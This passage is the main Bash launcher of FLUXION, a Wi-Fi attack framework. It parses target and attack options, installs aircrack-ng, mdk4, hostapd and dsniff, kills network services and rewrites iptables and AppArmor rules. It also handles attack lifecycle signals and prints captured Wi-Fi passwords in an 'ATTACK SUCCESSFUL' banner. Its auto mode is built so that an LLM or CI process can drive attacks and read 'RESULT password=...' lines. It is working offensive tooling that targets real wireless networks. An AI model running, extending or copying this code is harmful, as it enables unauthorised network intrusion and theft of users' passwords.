#!/usr/bin/env bash

# ============================================================ #
# ================== < FLUXION Parameters > ================== #
# ============================================================ #
# Path to the FLUXION executable script itself, and the directory containing it.
# Resolved once, up front, so it stays valid after the cd below and after any
# re-exec that relies on invoking this same script again.
readonly FLUXIONSelf=$(readlink -f "$0")
readonly FLUXIONPath=$(dirname "$FLUXIONSelf")

# Always run from the FLUXION directory; relative lookups (e.g. `ls language`) depend on it.
cd "$FLUXIONPath" || exit 1

# Path to directory containing the FLUXION library (scripts).
readonly FLUXIONLibPath="$FLUXIONPath/lib"

# Path to the temp. directory available to FLUXION & subscripts.
readonly FLUXIONWorkspacePath="${FLUXIONWorkspacePath:-/tmp/fluxspace}"
readonly FLUXIONIPTablesBackup="$FLUXIONPath/iptables-rules"

# Path to FLUXION's preferences file, to be loaded afterward.
readonly FLUXIONPreferencesFile="${FLUXIONPreferencesFile:-$FLUXIONPath/preferences/preferences.conf}"

# Constants denoting the reference noise floor & ceiling levels.
# These are used by the the wireless network scanner visualizer.
readonly FLUXIONNoiseFloor=-90
readonly FLUXIONNoiseCeiling=-60

readonly FLUXIONVersion=6
readonly FLUXIONRevision=43

# Declare window ration bigger = smaller windows
FLUXIONWindowRatio=4

# Allow to skip dependencies if required, not recommended
FLUXIONSkipDependencies=1

# Check if there are any missing dependencies
FLUXIONMissingDependencies=0


# ============================================================ #
# ================= < Script Sanity Checks > ================= #
# ============================================================ #
# Pre-parse flags that must run before root/X11 checks.
FLUXIONPreParseTMux=""
FLUXIONPreParseScanOnly=""
FLUXIONPreParseListIfaces=""
FLUXIONPreParseHelp=""
for arg in "$@"; do
  case "$arg" in
    -m|--multiplexer) FLUXIONPreParseTMux=1;;
    --scan-only) FLUXIONPreParseScanOnly=1;;
    --list-interfaces) FLUXIONPreParseListIfaces=1;;
    -h|--help|-v|--version) FLUXIONPreParseHelp=1;;
  esac
done

if [ $EUID -ne 0 ] && [ ! "$FLUXIONPreParseHelp" ] && [ ! "$FLUXIONPreParseListIfaces" ]; then
  echo -e "\\033[31mAborted, please execute the script as root.\\033[0m"; exit 1
fi

# Save original args for tmux re-exec.
readonly FLUXIONOriginalArgs=$(printf '%q ' "$@")

# If stdin is not a TTY (e.g., running from an LLM tool or CI) and we need
# tmux mode, re-exec under script(1) to allocate a pseudo-terminal.
if [ ! -t 0 ] && [ -z "$FLUXION_HAS_PTY" ] && [ "$FLUXIONPreParseTMux" ]; then
  export FLUXION_HAS_PTY=1
  exec 3>&1
  exec script -qc "$FLUXIONSelf $FLUXIONOriginalArgs" /dev/null
fi

# ===================== < Display Checks > ===================== #
if [ "$FLUXIONPreParseScanOnly" ] || [ "$FLUXIONPreParseListIfaces" ] || [ "$FLUXIONPreParseHelp" ]; then
  # These modes don't need a display at all.
  :
elif [ "$FLUXIONPreParseTMux" ]; then
  # tmux mode: verify tmux is installed instead of X11.
  if ! hash tmux 2>/dev/null; then
    echo -e "\\033[31mAborted, tmux is not installed.\\033[0m"; exit 2
  fi
else
  if [ ! "${DISPLAY:-}" ] || ! hash xdpyinfo 2>/dev/null || ! xdpyinfo &>/dev/null; then
    # No usable X11 display — fall back to tmux mode automatically.
    if ! hash tmux 2>/dev/null; then
      echo -e "\\033[31mAborted, no display available and tmux is not installed.\\033[0m"; exit 2
    fi
    FLUXIONPreParseTMux=1
    # Allocate a PTY if stdin is not a terminal (LLM, CI, etc.).
    if [ ! -t 0 ] && [ -z "$FLUXION_HAS_PTY" ]; then
      export FLUXION_HAS_PTY=1
      exec 3>&1
      exec script -qc "$FLUXIONSelf $FLUXIONOriginalArgs" /dev/null
    fi
  fi
fi

# ================ < Parameter Parser Check > ================ #
getopt --test > /dev/null # Assure enhanced getopt (returns 4).
if [ $? -ne 4 ]; then
  echo "\\033[31mAborted, enhanced getopt isn't available.\\033[0m"; exit 5
fi

# =============== < Working Directory Check > ================ #
if ! mkdir -p "$FLUXIONWorkspacePath" &> /dev/null; then
  echo "\\033[31mAborted, can't generate a workspace directory.\\033[0m"; exit 6
fi

# Once sanity check is passed, we can start to load everything.

# ============================================================ #
# =================== < Library Includes > =================== #
# ============================================================ #
source "$FLUXIONLibPath/installer/InstallerUtils.sh"
source "$FLUXIONLibPath/InterfaceUtils.sh"
source "$FLUXIONLibPath/SandboxUtils.sh"
source "$FLUXIONLibPath/FormatUtils.sh"
source "$FLUXIONLibPath/ColorUtils.sh"
source "$FLUXIONLibPath/IOUtils.sh"
source "$FLUXIONLibPath/HashUtils.sh"
source "$FLUXIONLibPath/HelpUtils.sh"
source "$FLUXIONLibPath/WindowUtils.sh"

# NOTE: These are configured after arguments are loaded (later).

# Write a clean timestamped status line for machine consumption (LLM, CI).
# In auto mode: appends to /tmp/fluxspace/fluxion.status and writes to fd 3
# (the original stdout preserved before the script(1) PTY wrapper).
# In interactive mode: no-op.
fluxion_status() {
  [ "$FLUXIONAuto" ] || return 0
  local ts=$(date '+%Y-%m-%dT%H:%M:%S')
  local msg="[$ts] $*"
  echo "$msg" >> "$FLUXIONWorkspacePath/fluxion.status" 2>/dev/null
  if { true >&3; } 2>/dev/null; then
    echo "$msg" >&3
  fi
}

# ============================================================ #
# =================== < Parse Parameters > =================== #
# ============================================================ #
if ! FLUXIONCLIArguments=$(
    getopt --options="vdkrinmthb:e:c:l:a:r" \
      --longoptions="debug,debug-log:,version,killer,installer,reloader,help,airmon-ng,multiplexer,target,test,auto,bssid:,essid:,channel:,language:,attack:,ratio,skip-dependencies,scan-time:,scan-only,list-interfaces,interface:,jammer-interface:,ap-interface:,ap-channel:,tracker-interface:,ap-service:,deauth-method:,kill-exclude:,timeout:,reg-domain:,band:" \
      --name="FLUXION V$FLUXIONVersion.$FLUXIONRevision" -- "$@"
  ); then
  echo -e "${CRed}Aborted$CClr, parameter error detected..."; exit 5
fi

AttackCLIArguments=${FLUXIONCLIArguments##* -- }
readonly FLUXIONCLIArguments=${FLUXIONCLIArguments%%-- *}
if [ "$AttackCLIArguments" = "$FLUXIONCLIArguments" ]; then
  AttackCLIArguments=""
fi


# ============================================================ #
# ================== < Load Configurables > ================== #
# ============================================================ #

# ============= < Argument Loaded Configurables > ============ #
eval set -- "$FLUXIONCLIArguments" # Set environment parameters.

#[ "$1" != "--" ] && readonly FLUXIONAuto=1 # Auto-mode if using CLI.
while [ "$1" != "" ] && [ "$1" != "--" ]; do
  case "$1" in
    -v|--version) echo "FLUXION V$FLUXIONVersion.$FLUXIONRevision"; exit;;
    -h|--help) fluxion_help; exit;;
    -d|--debug) readonly FLUXIONDebug=1;;
    --debug-log) FLUXIONDebugLog="$2"; shift;;
    -k|--killer) readonly FLUXIONWIKillProcesses=1;;
    -r|--reloader) readonly FLUXIONWIReloadDriver=1;;
    -n|--airmon-ng) readonly FLUXIONAirmonNG=1;;
    -m|--multiplexer) readonly FLUXIONTMux=1;;
    -b|--bssid) FluxionTargetMAC=$2; shift;;
    -e|--essid) FluxionTargetSSID=$2;
      # TODO: Rearrange declarations to have routines available for use here.
      # Keep in sync with fluxion_target_normalize_SSID.
      FluxionTargetSSIDClean=$(printf '%s\n' "$FluxionTargetSSID" | LC_ALL=C sed -r 's/[^A-Za-z0-9_-]+/_/g'); shift;;
    -c|--channel) FluxionTargetChannel=$2; shift;;
    -l|--language) FluxionLanguage=$2; shift;;
    -a|--attack) FluxionAttack=$2; shift;;
    -i|--install) FLUXIONSkipDependencies=0;;
    --ratio) FLUXIONWindowRatio=$2; shift;;
    --auto) readonly FLUXIONAuto=1;;
    --scan-time) FLUXIONScanTime=$2; shift;;
    --scan-only) readonly FLUXIONScanOnly=1;;
    --list-interfaces) FLUXIONListInterfaces=1;;
    --interface) FLUXIONInterface=$2; shift;;
    --skip-dependencies) readonly FLUXIONSkipDependencies=1;;
    --jammer-interface) FLUXIONJammerInterface=$2; shift;;
    --ap-interface) FLUXIONAPInterface=$2; shift;;
    --ap-channel) FLUXIONAPChannel=$2; shift;;
    --tracker-interface) FLUXIONTrackerInterface=$2; shift;;
    --ap-service) FLUXIONAPService=$2; shift;;
    --deauth-method) FLUXIONDeauthMethod=$2; shift;;
    --kill-exclude) FLUXIONKillExclude=$2; shift;;
    --timeout) FLUXIONTimeout=$2; shift;;
    --reg-domain) FLUXIONRegDomain=${2^^}; shift;;
    --band) FLUXIONBand=$2; shift;;
  esac
  shift # Shift new parameters
done

# Propagate no-display tmux fallback (set during pre-parse) into FLUXIONTMux.
if [ "$FLUXIONPreParseTMux" ] && [ "$FLUXIONTMux" != "1" ]; then
  readonly FLUXIONTMux=1
fi

# Default scan time for auto mode.
if [ -z "$FLUXIONScanTime" ]; then
  FLUXIONScanTime=30
fi

# Scan-only mode implies auto + killer.
if [ "$FLUXIONScanOnly" ]; then
  if [ "$FLUXIONAuto" != "1" ]; then
    readonly FLUXIONAuto=1
  fi
fi

# Auto mode implies killer mode (can't prompt user about interfering processes).
if [ "$FLUXIONAuto" ] && [ "$FLUXIONWIKillProcesses" != "1" ]; then
  readonly FLUXIONWIKillProcesses=1
fi

shift # Remove "--" to prepare for attacks to read parameters.
# Executable arguments are handled after subroutine definition.

# =================== < User Preferences > =================== #
# Load user-defined preferences if there's an executable script.
# If no script exists, prepare one for the user to store config.
# WARNING: Preferences file must assure no redeclared constants.
if [ $EUID -eq 0 ]; then
  if [ -x "$FLUXIONPreferencesFile" ]; then
    source "$FLUXIONPreferencesFile"
  else
    echo '#!/usr/bin/env bash' > "$FLUXIONPreferencesFile"
    chmod u+x "$FLUXIONPreferencesFile"
  fi
fi

# ================ < Configurable Constants > ================ #
if [ "$FLUXIONAuto" != "1" ]; then # If defined, assure 1.
  readonly FLUXIONAuto=${FLUXIONAuto:+1}
fi

if [ "$FLUXIONDebug" != "1" ]; then # If defined, assure 1.
  readonly FLUXIONDebug=${FLUXIONDebug:+1}
fi

if [ "$FLUXIONAirmonNG" != "1" ]; then # If defined, assure 1.
  readonly FLUXIONAirmonNG=${FLUXIONAirmonNG:+1}
fi

if [ "$FLUXIONWIKillProcesses" != "1" ]; then # If defined, assure 1.
  readonly FLUXIONWIKillProcesses=${FLUXIONWIKillProcesses:+1}
fi

if [ "$FLUXIONWIReloadDriver" != "1" ]; then # If defined, assure 1.
  readonly FLUXIONWIReloadDriver=${FLUXIONWIReloadDriver:+1}
fi

# FLUXIONDebug [Normal Mode "" / Developer Mode 1]
if [ $FLUXIONDebug ]; then
  # Use custom debug log path if specified, otherwise default to /tmp
  if [ -z "$FLUXIONDebugLog" ]; then
    FLUXIONDebugLog="/tmp/fluxion.debug.log"
  fi
  :> "$FLUXIONDebugLog"
  readonly FLUXIONOutputDevice="$FLUXIONDebugLog"
  readonly FLUXIONHoldXterm="-hold"
  echo "Debug log: $FLUXIONDebugLog"
else
  readonly FLUXIONOutputDevice=/dev/null
  readonly FLUXIONHoldXterm=""
fi

# Initialize window system (xterm or tmux).
fluxion_window_init

# Truncate status file for clean auto-mode progress reporting.
[ "$FLUXIONAuto" ] && : > "$FLUXIONWorkspacePath/fluxion.status" 2>/dev/null

# ================ < Configurable Variables > ================ #
readonly FLUXIONPromptDefault="$CRed[${CSBlu}fluxion$CSYel@$CSWht$HOSTNAME$CClr$CRed]-[$CSYel~$CClr$CRed]$CClr "
FLUXIONPrompt=$FLUXIONPromptDefault

readonly FLUXIONVLineDefault="$CRed[$CSYel*$CClr$CRed]$CClr"
FLUXIONVLine=$FLUXIONVLineDefault

# ================== < Library Parameters > ================== #
readonly InterfaceUtilsOutputDevice="$FLUXIONOutputDevice"

readonly SandboxWorkspacePath="$FLUXIONWorkspacePath"
readonly SandboxOutputDevice="$FLUXIONOutputDevice"

readonly InstallerUtilsWorkspacePath="$FLUXIONWorkspacePath"
readonly InstallerUtilsOutputDevice="$FLUXIONOutputDevice"
readonly InstallerUtilsNoticeMark="$FLUXIONVLine"

readonly PackageManagerLog="$InstallerUtilsWorkspacePath/package_manager.log"

declare  IOUtilsHeader="fluxion_header"
readonly IOUtilsQueryMark="$FLUXIONVLine"
readonly IOUtilsPrompt="$FLUXIONPrompt"

readonly HashOutputDevice="$FLUXIONOutputDevice"

# ============================================================ #
# =================== < Default Language > =================== #
# ============================================================ #
# Set by default in case fluxion is aborted before setting one.
source "$FLUXIONPath/language/en.sh"

# ============================================================ #
# ================== < Startup & Shutdown > ================== #
# ============================================================ #

# Detect AppArmor-confined tools and add workspace access rules so fluxion
# can use them with its own config/data files in FLUXIONWorkspacePath.
# This is idempotent: rules already containing the workspace path are skipped.
fluxion_configure_apparmor() {
  # AppArmor must be present and manageable.
  [ -d /sys/kernel/security/apparmor ] || return 0
  [ -d /etc/apparmor.d/local ] || return 0
  hash apparmor_parser 2>/dev/null || return 0

  local changed=0

  # kea-dhcp4: needs read access to config file and rw+link access to lease file.
  local keaProfile="/etc/apparmor.d/usr.sbin.kea-dhcp4"
  local keaLocal="/etc/apparmor.d/local/usr.sbin.kea-dhcp4"
  if [ -f "$keaProfile" ] && ! grep -qF "$FLUXIONWorkspacePath" "$keaLocal" 2>/dev/null; then
    printf '# Allow fluxion workspace access (added by fluxion)\n%s/ r,\n%s/** rwl,\n' \
      "$FLUXIONWorkspacePath" "$FLUXIONWorkspacePath" >> "$keaLocal"
    apparmor_parser -r "$keaProfile" &>/dev/null
    changed=1
  fi

  if [ "$changed" = "1" ]; then
    echo -e "$FLUXIONVLine AppArmor profiles updated for fluxion workspace."
  fi
}

fluxion_startup() {
  if [ "$FLUXIONDebug" ]; then return 1; fi

  # Make sure that we save the iptable files
  iptables-save >"$FLUXIONIPTablesBackup"
  local banner=()

  format_center_literals \
    " ⌠▓▒▓▒   ⌠▓╗     ⌠█┐ ┌█   ┌▓\  /▓┐   ⌠▓╖   ⌠◙▒▓▒◙   ⌠█\  ☒┐"
  banner+=("$FormatCenterLiterals")
  format_center_literals \
    " ║▒_     │▒║     │▒║ ║▒    \▒\/▒/    │☢╫   │▒┌╤┐▒   ║▓▒\ ▓║"
  banner+=("$FormatCenterLiterals")
  format_center_literals \
    " ≡◙◙     ║◙║     ║◙║ ║◙      ◙◙      ║¤▒   ║▓║☯║▓   ♜◙\✪\◙♜"
  banner+=("$FormatCenterLiterals")
  format_center_literals \
    " ║▒      │▒║__   │▒└_┘▒    /▒/\▒\    │☢╫   │▒└╧┘▒   ║█ \▒█║"
  banner+=("$FormatCenterLiterals")
  format_center_literals \
    " ⌡▓      ⌡◘▒▓▒   ⌡◘▒▓▒◘   └▓/  \▓┘   ⌡▓╝   ⌡◙▒▓▒◙   ⌡▓  \▓┘"
  banner+=("$FormatCenterLiterals")
  format_center_literals \
    "¯¯¯     ¯¯¯¯¯¯  ¯¯¯¯¯¯¯  ¯¯¯    ¯¯¯ ¯¯¯¯  ¯¯¯¯¯¯¯  ¯¯¯¯¯¯¯¯"
  banner+=("$FormatCenterLiterals")

  clear

  if [ "$FLUXIONAuto" ]; then echo -e "$CBlu"; else echo -e "$CRed"; fi

  for line in "${banner[@]}"; do
    echo "$line"; sleep 0.05
  done

  echo # Do not remove.

  sleep 0.1
  local -r fluxionRepository="https://github.com/FluxionNetwork/fluxion"
  format_center_literals "${CGrn}Site: ${CRed}$fluxionRepository$CClr"
  echo -e "$FormatCenterLiterals"

  sleep 0.1
  local -r versionInfo="${CSRed}FLUXION $FLUXIONVersion$CClr"
  local -r revisionInfo="(rev. $CSBlu$FLUXIONRevision$CClr)"
  local -r credits="by$CCyn FluxionNetwork$CClr"
  format_center_literals "$versionInfo $revisionInfo $credits"
  echo -e "$FormatCenterLiterals"

  sleep 0.1
  if [ ! "$FLUXIONAuto" ]; then
    local -r fluxionDomain="raw.githubusercontent.com"
    local -r fluxionPath="FluxionNetwork/fluxion/master/fluxion.sh"
    local -r updateDomain="github.com"
    local -r updatePath="FluxionNetwork/fluxion/archive/master.zip"
    if installer_utils_check_update "https://$fluxionDomain/$fluxionPath" \
      "FLUXIONVersion=" "FLUXIONRevision=" \
      $FLUXIONVersion $FLUXIONRevision; then
      if installer_utils_run_update "https://$updateDomain/$updatePath" \
        "FLUXION-V$FLUXIONVersion.$FLUXIONRevision" "$FLUXIONPath"; then
        fluxion_shutdown
      fi
    fi
  fi

  echo # Do not remove.

  local requiredCLITools=(
    "aircrack-ng" "bc" "awk:awk|gawk|mawk"
    "curl" "cowpatty" "kea-dhcp4:kea-dhcp4-server|kea" "7zr:7zip-reduced|p7zip" "hostapd" "lighttpd"
    "iw" "macchanger" "mdk4" "dsniff" "nmap" "openssl"
    "php-cgi" "rfkill" "unzip" "route:net-tools"
    "fuser:psmisc" "killall:psmisc"
    "iptables" "iptables-save:iptables" "iptables-restore:iptables"
  )

  # Add display-mode-specific dependency.
  if [ "$FLUXIONDisplayMode" = "tmux" ]; then
    requiredCLITools+=("tmux")
  else
    requiredCLITools+=("xterm")
  fi


    local depRetryCount=0
    while ! installer_utils_check_dependencies requiredCLITools[@]; do
        if ! installer_utils_run_dependencies InstallerUtilsCheckDependencies[@]; then
            echo
            echo -e "${CRed}Dependency installation failed!$CClr"
            if [ "$FLUXIONAuto" ]; then
                depRetryCount=$((depRetryCount + 1))
                if [ $depRetryCount -ge 2 ]; then
                    echo -e "${CRed}Auto mode: dependency install failed after retry, exiting.$CClr"
                    exit 7
                fi
                echo "Auto mode: retrying dependency install..."
                sleep 2
            else
                echo    "Press enter to retry, ctrl+c to exit..."
                read -r bullshit
            fi
        fi
    done
    if [ $FLUXIONMissingDependencies -eq 1 ]  && [ $FLUXIONSkipDependencies -eq 1 ];then
        echo -e "\n\n"
        format_center_literals "[ ${CSRed}Missing dependencies: try to install using ./fluxion.sh -i${CClr} ]"
        echo -e "$FormatCenterLiterals"; sleep 3

        exit 7
    fi

  # lighttpd's package auto-enables the system service on install; disable it
  # so it doesn't occupy port 80 or conflict with fluxion's own instance.
  if hash lighttpd 2>/dev/null && hash systemctl 2>/dev/null; then
    systemctl stop lighttpd &>/dev/null || true
    systemctl disable lighttpd &>/dev/null || true
  fi

  fluxion_configure_apparmor

  echo -e "\\n\\n" # This echo is for spacing
}

fluxion_shutdown() {
  # Close the clean-output fd if it was opened for the script(1) PTY wrapper.
  { exec 3>&-; } 2>/dev/null

  # Clean up any tmux windows we created.
  if type -t fluxion_window_cleanup &> /dev/null; then
    fluxion_window_cleanup
  fi

  # Show the header if the subroutine has already been loaded.
  if type -t fluxion_header &> /dev/null; then
    fluxion_header
  fi

  echo -e "$CWht[$CRed-$CWht]$CRed $FLUXIONCleanupAndClosingNotice$CClr"

  # Get running processes we might have to kill before exiting.
  local processes
  readarray processes < <(ps -A)

  # Currently, fluxion is only responsible for killing airodump-ng, since
  # fluxion explicitly uses it to scan for candidate target access points.
  # NOTICE: Processes started by subscripts, such as an attack script,
  # MUST BE TERMINATED BY THAT SCRIPT in the subscript's abort handler.
  local -r targets=("airodump-ng")

  local targetID # Program identifier/title
  for targetID in "${targets[@]}"; do
    # Get PIDs of all programs matching targetPID
    local targetPID
    targetPID=$(
      echo "${processes[@]}" | awk '$4~/'"$targetID"'/{print $1}'
    )
    if [ ! "$targetPID" ]; then continue; fi
    echo -e "$CWht[$CRed-$CWht] `io_dynamic_output $FLUXIONKillingProcessNotice`"
    kill -s SIGKILL $targetPID &>> $FLUXIONOutputDevice
  done
  kill -s SIGKILL $authService &>> $FLUXIONOutputDevice

  # Assure changes are reverted if installer was activated.
  if [ "$PackageManagerCLT" ]; then
    echo -e "$CWht[$CRed-$CWht] "$(
      io_dynamic_output "$FLUXIONRestoringPackageManagerNotice"
    )"$CClr"
    # Notice: The package manager has already been restored at this point.
    # InstallerUtils assures the manager is restored after running operations.
  fi

  # If allocated interfaces exist, deallocate them now.
  if [ ${#FluxionInterfaces[@]} -gt 0 ]; then
    local interface
    for interface in "${!FluxionInterfaces[@]}"; do
      # Only deallocate fluxion or airmon-ng created interfaces.
      if [[ "$interface" == "flux"* || "$interface" == *"mon"* || "$interface" == "prism"* ]]; then
        fluxion_deallocate_interface "$interface"
      fi
    done
  fi

  echo -e "$CWht[$CRed-$CWht] $FLUXIONDisablingCleaningIPTablesNotice$CClr"
  if [ -f "$FLUXIONIPTablesBackup" ]; then
    iptables-restore <"$FLUXIONIPTablesBackup" \
      &>> $FLUXIONOutputDevice
    rm -f "$FLUXIONIPTablesBackup"
  else
    iptables --flush
    iptables --table nat --flush
    iptables --delete-chain
    iptables --table nat --delete-chain
  fi

  echo -e "$CWht[$CRed-$CWht] $FLUXIONRestoringTputNotice$CClr"
  tput cnorm

  if [ ! $FLUXIONDebug ]; then
    echo -e "$CWht[$CRed-$CWht] $FLUXIONDeletingFilesNotice$CClr"
    sandbox_remove_workfile "$FLUXIONWorkspacePath/*"
  fi

  if [ $FLUXIONWIKillProcesses ]; then
    echo -e "$CWht[$CRed-$CWht] $FLUXIONRestartingNetworkManagerNotice$CClr"

    # TODO: Add support for other network managers (wpa_supplicant?).
    if [ ! -x "$(command -v systemctl)" ]; then
        if [ -x "$(command -v service)" ];then
        service network-manager restart &>> $FLUXIONOutputDevice &
        service networkmanager restart &>> $FLUXIONOutputDevice &
        service networking restart &>> $FLUXIONOutputDevice &
      fi
    else
      systemctl restart network-manager.service &>> $FLUXIONOutputDevice &
    fi
  fi

  echo -e "$CWht[$CGrn+$CWht] $CGrn$FLUXIONCleanupSuccessNotice$CClr"
  echo -e "$CWht[$CGrn+$CWht] $CGry$FLUXIONThanksSupportersNotice$CClr"

  sleep 3

  clear

  exit 0
}


# ============================================================ #
# ================== < Helper Subroutines > ================== #
# ============================================================ #
# The following will kill the parent proces & all its children.
fluxion_kill_lineage() {
  if [ ${#@} -lt 1 ]; then return -1; fi

  if [ ! -z "$2" ]; then
    local -r options=$1
    local match=$2
  else
    local -r options=""
    local match=$1
  fi

  # Check if the match isn't a number, but a regular expression.
  # The following might
  if ! [[ "$match" =~ ^[0-9]+$ ]]; then
    match=$(pgrep -f "$match" 2>> $FLUXIONOutputDevice)
  fi

  # Check if we've got something to kill, abort otherwise.
  if [ -z "$match" ]; then return -2; fi

  # $match may hold several newline-separated PIDs; join them into a comma list
  # so pgrep -P gets a valid parent-PID list instead of being word-split into
  # a ppid plus a bogus pattern.
  local matchParents=$(echo "$match" | paste -sd, -)
  kill $options $(pgrep -P "$matchParents" 2>> $FLUXIONOutputDevice) \
    &>> $FLUXIONOutputDevice
  kill $options $match &>> $FLUXIONOutputDevice
}


# ============================================================ #
# ================= < Handler Subroutines > ================== #
# ============================================================ #
# Delete log only in Normal Mode !
fluxion_conditional_clear() {
  # Clear if we're not in debug mode
  if [ ! $FLUXIONDebug ]; then clear; fi
}

fluxion_conditional_bail() {
  echo ${1:-"Something went wrong, whoops! (report this)"}
  sleep 5
  if [ ! $FLUXIONDebug ]; then
    fluxion_handle_exit
    return 1
  fi
  if [ "$FLUXIONAuto" ]; then return 0; fi
  echo "Press any key to continue execution..."
  read -r bullshit
}

# ERROR Report only in Developer Mode
if [ $FLUXIONDebug ]; then
  fluxion_error_report() {
    echo "Exception caught @ line #$1"
  }

  trap 'fluxion_error_report $LINENO' ERR
fi

fluxion_handle_abort_attack() {
  if [ $(type -t stop_attack) ]; then
    stop_attack &>> $FLUXIONOutputDevice
    unprep_attack &>> $FLUXIONOutputDevice
  else
    echo "Attack undefined, can't stop anything..." >> $FLUXIONOutputDevice
  fi

  fluxion_target_tracker_stop
}

# In case of abort signal, abort any attacks currently running.
trap fluxion_handle_abort_attack SIGABRT

fluxion_handle_exit() {
  # Read success state NOW, before fluxion_handle_abort_attack or
  # fluxion_shutdown touch the workspace. Note: fluxion_shutdown calls
  # exit 0 itself so nothing after it ever runs.
  local _successPassword=""
  local _successSSID="$FluxionTargetSSID"
  local _successMAC="$FluxionTargetMAC"
  if [ -f "$FLUXIONWorkspacePath/status.txt" ] && \
     [ -f "$FLUXIONWorkspacePath/candidate.txt" ]; then
    _successPassword=$(cat "$FLUXIONWorkspacePath/candidate.txt" 2>/dev/null)
  fi

  fluxion_handle_abort_attack

  # Show success banner BEFORE fluxion_shutdown clears the screen and exits.
  if [ -n "$_successPassword" ]; then
    local _logFile=""
    if [ -n "${CaptivePortalNetLog:-}" ]; then
      _logFile=$(ls -t "$CaptivePortalNetLog"/*"$_successMAC"* 2>/dev/null | head -1)
    fi

    tput cnorm 2>/dev/null
    clear
    echo
    echo -e "  ${CSGrn}+-----------------------------------------------+${CClr}"
    echo -e "  ${CSGrn}|           ATTACK SUCCESSFUL                   |${CClr}"
    echo -e "  ${CSGrn}+-----------------------------------------------+${CClr}"
    printf "  ${CGrn}  Network  :${CClr} ${CSWht}%s${CClr}\n" "$_successSSID"
    printf "  ${CGrn}  BSSID    :${CClr} ${CSWht}%s${CClr}\n" "$_successMAC"
    printf "  ${CYel}  Password :${CClr} ${CSYel}%s${CClr}\n" "$_successPassword"
    if [ -n "$_logFile" ]; then
      printf "  ${CGrn}  Log      :${CClr} ${CSWht}%s${CClr}\n" "$_logFile"
    fi
    echo -e "  ${CSGrn}+-----------------------------------------------+${CClr}"
    echo
    if [ -z "${FLUXIONAuto:-}" ]; then
      read -rp "  Press Enter to clean up and exit... " _
      echo
    else
      sleep 10
    fi
  fi

  # Report final result for machine consumption (LLM, CI).
  if [ "$FLUXIONAuto" ]; then
    local _hsFile="$FLUXIONPath/attacks/Handshake Snooper/handshakes/${FluxionTargetSSIDClean}-${FluxionTargetMAC}.cap"
    if [ -n "$_successPassword" ]; then
      fluxion_status "RESULT password=$_successPassword ssid=$_successSSID bssid=$_successMAC"
    elif [ -f "$_hsFile" ]; then
      fluxion_status "RESULT handshake=$_hsFile ssid=$_successSSID bssid=$_successMAC"
    else
      fluxion_status "RESULT none"
    fi
  fi

  fluxion_shutdown
}

# In case of unexpected termination, run fluxion_shutdown.
trap fluxion_handle_exit SIGINT SIGHUP


fluxion_handle_target_change() {
  echo "Target change signal received!" >> $FLUXIONOutputDevice

  local targetInfo
  readarray -t targetInfo < "$FLUXIONWorkspacePath/target_info.txt"

  FluxionTargetMAC=${targetInfo[0]}
  FluxionTargetSSID=${targetInfo[1]}
  FluxionTargetChannel=${targetInfo[2]}

  FluxionTargetSSIDClean=$(fluxion_target_normalize_SSID)

  if ! stop_attack; then
    fluxion_conditional_bail "Target tracker failed to stop attack."
  fi

  if ! unprep_attack; then
    fluxion_conditional_bail "Target tracker failed to unprep attack."
  fi

  if ! load_attack "$FLUXIONPath/attacks/$FluxionAttack/attack.conf"; then
    fluxion_conditional_bail "Target tracker failed to load attack."
  fi

  if ! prep_attack; then
    fluxion_conditional_bail "Target tracker failed to prep attack."
  fi

  # Restart attack services and tracker without blocking on user input.
  # NOTE: Do NOT call fluxion_run_attack here as it blocks on io_query_choice.
  start_attack
  fluxion_target_tracker_start
}

# If target monitoring enabled, act on changes.
trap fluxion_handle_target_change SIGALRM

fluxion_handle_target_absent() {
  echo "Target absent signal received." >> $FLUXIONOutputDevice
  if [ "$(type -t pause_attack)" = "function" ]; then
    pause_attack &>> $FLUXIONOutputDevice
  fi
}

fluxion_handle_target_present() {
  echo "Target present signal received." >> $FLUXIONOutputDevice
  if [ "$(type -t resume_attack)" = "function" ]; then
    resume_attack &>> $FLUXIONOutputDevice
  fi
}

trap fluxion_handle_target_absent SIGUSR1
trap fluxion_handle_target_present SIGUSR2


# ============================================================ #
# =============== < Resolution & Positioning > =============== #
# ============================================================ #
fluxion_set_resolution() { # Windows + Resolution

  # In tmux/headless mode, geometry variables are unused; skip X11 resolution detection.
  if [ "$FLUXIONDisplayMode" = "tmux" ] || [ "$FLUXIONDisplayMode" = "headless" ]; then
    TOPLEFT="" ; TOPRIGHT="" ; TOP=""
    BOTTOMLEFT="" ; BOTTOMRIGHT="" ; BOTTOM=""
    LEFT="" ; RIGHT=""
    TOPLEFTBIG="" ; TOPRIGHTBIG=""
    return 0
  fi

  # Get dimensions
  # Verify this works on Kali before commiting.
  # shopt -s checkwinsize; (:;:)
  # SCREEN_SIZE_X="$LINES"
  # SCREEN_SIZE_Y="$COLUMNS"

  SCREEN_SIZE=$(xdpyinfo | grep dimension | awk '{print $4}' | tr -d "(")
  SCREEN_SIZE_X=$(printf '%.*f\n' 0 $(echo $SCREEN_SIZE | sed -e s'/x/ /'g | awk '{print $1}'))
  SCREEN_SIZE_Y=$(printf '%.*f\n' 0 $(echo $SCREEN_SIZE | sed -e s'/x/ /'g | awk '{print $2}'))

  # Calculate proportional windows
  if hash bc ;then
    PROPOTION=$(echo $(awk "BEGIN {print $SCREEN_SIZE_X/$SCREEN_SIZE_Y}")/1 | bc)
    NEW_SCREEN_SIZE_X=$(echo $(awk "BEGIN {print $SCREEN_SIZE_X/$FLUXIONWindowRatio}")/1 | bc)
    NEW_SCREEN_SIZE_Y=$(echo $(awk "BEGIN {print $SCREEN_SIZE_Y/$FLUXIONWindowRatio}")/1 | bc)

    NEW_SCREEN_SIZE_BIG_X=$(echo $(awk "BEGIN {print 1.5*$SCREEN_SIZE_X/$FLUXIONWindowRatio}")/1 | bc)
    NEW_SCREEN_SIZE_BIG_Y=$(echo $(awk "BEGIN {print 1.5*$SCREEN_SIZE_Y/$FLUXIONWindowRatio}")/1 | bc)

    SCREEN_SIZE_MID_X=$(echo $(($SCREEN_SIZE_X + ($SCREEN_SIZE_X - 2 * $NEW_SCREEN_SIZE_X) / 2)))
    SCREEN_SIZE_MID_Y=$(echo $(($SCREEN_SIZE_Y + ($SCREEN_SIZE_Y - 2 * $NEW_SCREEN_SIZE_Y) / 2)))

    # Upper windows
    TOPLEFT="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y+0+0"
    TOPRIGHT="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y-0+0"
    TOP="-geometry $NEW_SCREEN_SIZE_Xx$NEW_SCREEN_SIZE_Y+$SCREEN_SIZE_MID_X+0"

